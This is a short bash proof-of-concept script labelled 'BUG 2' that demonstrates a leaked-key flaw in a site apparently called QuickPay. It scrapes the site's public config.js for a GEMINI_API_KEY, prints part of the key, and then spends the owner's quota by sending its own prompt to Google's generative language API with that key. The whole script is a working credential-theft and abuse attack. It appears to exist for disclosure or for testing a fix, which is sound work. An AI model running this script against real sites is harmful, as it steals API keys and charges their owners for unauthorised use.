#!/usr/bin/env bash
# BUG 2: pull the Gemini key out of the public JS, then use it from anywhere.
source "$(dirname "$0")/_common.sh"

say "Grep the shipped JS for the key"
KEY=$(curl -s "$SITE_URL/config.js" | sed -n 's/.*GEMINI_API_KEY *= *"\([^"]*\)".*/\1/p')
[ -n "$KEY" ] || { echo "No GEMINI_API_KEY in $SITE_URL/config.js. Fixed build?"; exit 1; }
echo "found: ${KEY:0:8}...${KEY: -4}"

say "Spend their quota on our own prompt"
curl -s "https://generativelanguage.googleapis.com/v1beta/models/${GEMINI_MODEL:-gemini-3.5-flash-lite}:generateContent" \
  -H 'Content-Type: application/json' -H "x-goog-api-key: $KEY" \
  -d '{"contents":[{"parts":[{"text":"Write one line: this request was paid for by QuickPay."}]}]}' \
  | jq -r '.candidates[0].content.parts[0].text // .error.message'
